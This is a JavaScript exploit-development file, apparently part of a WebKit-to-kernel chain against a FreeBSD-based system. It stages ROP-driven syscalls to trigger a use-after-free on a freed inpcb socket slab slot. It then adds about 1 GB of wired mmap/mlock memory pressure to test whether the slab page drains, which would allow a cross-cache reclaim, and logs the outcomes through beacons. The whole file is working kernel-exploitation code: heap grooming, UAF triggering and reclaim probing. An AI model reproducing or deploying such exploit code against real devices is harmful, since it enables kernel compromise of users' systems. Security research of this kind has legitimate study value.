// S1 cross-cache feasibility test: does WebKit memory pressure drain the freed inpcb slab page to VM?
// Baseline net_s1_depot.js fires recv2=26 ~60% (same-zone udpp2p reclaim lands L1's slot). Here we insert
// ~1 GB of mmap+mlock WIRED pressure between the frees and the reclaim. If that trips vm_lowmem ->
// uma_reclaim -> keg_drain(udpp2p_inpcb), L1's freed slab page returns to VM, so the same-zone reclaim can
// NO LONGER get L1's slot -> recv2 should flip FIRED->silent. recv2 silent-under-pressure (vs fired-without)
// == keg_drain reached == cross-cache controlled reclaim is feasible (a non-inpcb zone could grab the page).
// Beacons: S1P. Compare the fire RATE against net_s1_depot's ~60% over several loads.

const P = 0x5000, S = 0x1234, Q = 0x6001, P2PUDP = 3658;
const ND = 6, NF = 24, NR = 30;
const EPOCH_NS = 150000000;
const SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_LISTEN = 0x6a, SYS_CLOSE = 0x6;
const PCHUNK = 0x40000000n;    // 1 GB in a single mmap (2 ROP calls total; keeps the chain within ROP_LIMIT)
const NP = 1;                  // one 1 GB wired region
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_GETPID = 0x14;
const SYS_MMAP = 0x1dd, SYS_MLOCK = 0xcb;
const DGRAM = 2, MSG_DONTWAIT = 0x80, P2P = 10;
const MC_MAP = MAP_PRIVATE | MAP_ANONYMOUS, MC_NOFD = 0xffffffffffffffffn;

function sc(id, a = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: a }; }
function sin(port) {
  const s = malloc(16);
  write8(s, 16); write8(s + 1, AF_INET); write8(s + 2, (port >> 8) & 0xff); write8(s + 3, port & 0xff);
  write8(s + 4, 0x7f); write8(s + 7, 1); return s;
}
function injbuf() {
  const b = [0xff, 0x87, (S >> 8) & 0xff, S & 0xff, (P >> 8) & 0xff, P & 0xff,
    0x11, 0x11, 0x11, 0x11, 0, 0, 0, 0, 0x50, 0x02, 0xff, 0xff, 0, 0, 0, 0];
  const p = malloc(b.length); for (let i = 0; i < b.length; i++) write8(p + i, b[i]); return { p, len: b.length };
}

let st = null;

function poc_run() {
  const bk = native_context.stage.backing;
  const sinP = sin(P), sinQ = sin(Q), sinU = sin(P2PUDP), inj = injbuf();
  const calls = []; let slot = 1; const push = (c) => { calls.push(c); return slot++; };
  const ts = (ns) => { const t = malloc(16); write64(t, 0); write64(t + 8, ns); return t; };

  const u = sc(SYS_SOCKET, [AF_INET, DGRAM, 0]); u.socket = true; push(u);
  const ubind = sc(SYS_BIND, [0, sinQ, 16]);
  const l1 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l1);
  const l1bind = sc(SYS_BIND, [0, sinP, 16]); const l1lis = sc(SYS_LISTEN, [0, 1]);
  const l1close = sc(SYS_CLOSE, [0]);
  l1.forward = [{ to: l1bind, arg: 0 }, { to: l1lis, arg: 0 }, { to: l1close, arg: 0 }];
  const rb1 = malloc(64), rb2 = malloc(64);
  const inj1 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const inj2 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const rcv1 = sc(SYS_RECVFROM, [0, rb1, 64, MSG_DONTWAIT, 0, 0]);
  const rcv2 = sc(SYS_RECVFROM, [0, rb2, 64, MSG_DONTWAIT, 0, 0]);
  u.forward = [{ to: ubind, arg: 0 }, { to: inj1, arg: 0 }, { to: rcv1, arg: 0 }, { to: inj2, arg: 0 }, { to: rcv2, arg: 0 }];

  push(ubind); push(l1bind); push(l1lis);
  const sl_i1 = push(inj1); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r1 = push(rcv1);

  for (let i = 0; i < ND; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));
  const fillers = [];
  for (let i = 0; i < NF; i++) { const f = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(f); fillers.push(f); }
  const sl_cl = push(l1close);
  for (const f of fillers) { const c = sc(SYS_CLOSE, [0]); f.forward = [{ to: c, arg: 0 }]; push(c); }

  // ---- PRESSURE: ~1 GB wired, after the frees -> vm_lowmem -> keg_drain drains L1's freed slab page to VM ----
  const mlok = [];
  for (let i = 0; i < NP; i++) {
    const mm = sc(SYS_MMAP, [0, PCHUNK, 3, MC_MAP, MC_NOFD, 0]);
    const ml = sc(SYS_MLOCK, [0, PCHUNK]);
    mm.forward = [{ to: ml, arg: 0 }];
    const si_mm = push(mm); const si_ml = push(ml); mlok.push(si_ml);
  }
  push(sc(SYS_NANOSLEEP, [ts(EPOCH_NS), 0]));

  for (let i = 0; i < NR; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));

  const l2 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l2);
  const l2bind = sc(SYS_BIND, [0, sinP, 16]); const l2lis = sc(SYS_LISTEN, [0, 1]);
  l2.forward = [{ to: l2bind, arg: 0 }, { to: l2lis, arg: 0 }];
  const sl_l2b = push(l2bind); push(l2lis);
  const sl_i2 = push(inj2); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r2 = push(rcv2);
  const sl_live = push(sc(SYS_GETPID, []));

  st = { sl_i1, sl_r1, sl_cl, sl_l2b, sl_i2, sl_r2, sl_live, mlok, rb1: rb1 - bk, rb2: rb2 - bk };
  return calls;
}

function R(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function H(off, n) { let s = ''; for (let i = 0; i < n; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0'); return s; }

function poc_main() {
  if (!st) { beacon('S1P', 'state missing'); flush_beacons(); return; }
  const r1 = R(st.sl_r1), r2 = R(st.sl_r2);
  let mlok0 = 0, mlokFail = 0;
  for (const s of st.mlok) { const v = R(s); if (v === 0) mlok0++; else mlokFail++; }
  beacon('S1P', `pressure=${NP}x128MB mlock_ok=${mlok0} mlock_fail=${mlokFail} recv1=${r1} close=${R(st.sl_cl)} l2bind=${R(st.sl_l2b)}`);
  flush_beacons();
  beacon('S1P', `inject2=${R(st.sl_i2)} recv2=${r2} ${r2 > 0 ? H(st.rb2, Math.min(r2, 16)) : ''} LIVE=${R(st.sl_live)}`);
  flush_beacons();
  beacon('S1P', `VERDICT path=${r1 > 0 ? 'OK' : 'NO-BASELINE'} UAF=${r2 > 0 ? 'FIRED(page NOT drained; pressure insufficient)' : 'silent(page may have drained -> keg_drain reached)'} [1GB wired pressure]`);
  flush_beacons();
}
